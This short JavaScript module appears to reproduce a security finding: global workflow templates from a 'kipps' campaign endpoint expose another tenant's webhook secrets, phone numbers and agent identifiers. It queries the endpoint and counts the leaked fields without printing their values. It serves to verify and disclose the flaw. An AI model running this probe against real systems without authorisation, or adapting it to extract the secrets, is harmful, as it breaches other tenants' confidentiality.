import { kippsRequest } from "../kipps-client.js";

const leakedNodeKeys = ["webhookSecret", "phoneNumber", "campaignUuid", "agentId", "agentName", "integrationId"];

function collectGlobalTemplates(templates) {
  return templates.filter((template) => template.organization === null);
}

function countLeakedKeys(globalTemplates) {
  const counts = {};
  for (const key of leakedNodeKeys) {
    counts[key] = 0;
  }
  for (const template of globalTemplates) {
    const nodes = template.workflow_data?.nodes ?? [];
    for (const node of nodes) {
      const data = node.data ?? {};
      for (const key of leakedNodeKeys) {
        if (typeof data[key] === "string" && data[key].length > 0) {
          counts[key] += 1;
        }
      }
    }
  }
  return counts;
}

export async function reproduceWorkflowTemplatesLeak() {
  const response = await kippsRequest("/campaign/workflow-templates/");
  const globalTemplates = collectGlobalTemplates(response.json());
  const leakedCounts = countLeakedKeys(globalTemplates);

  return {
    id: "S1",
    title: "Global workflow templates expose another tenant's secrets",
    endpoint: "GET /campaign/workflow-templates/",
    status: response.status,
    globalTemplateCount: globalTemplates.length,
    leakedCounts,
  };
}
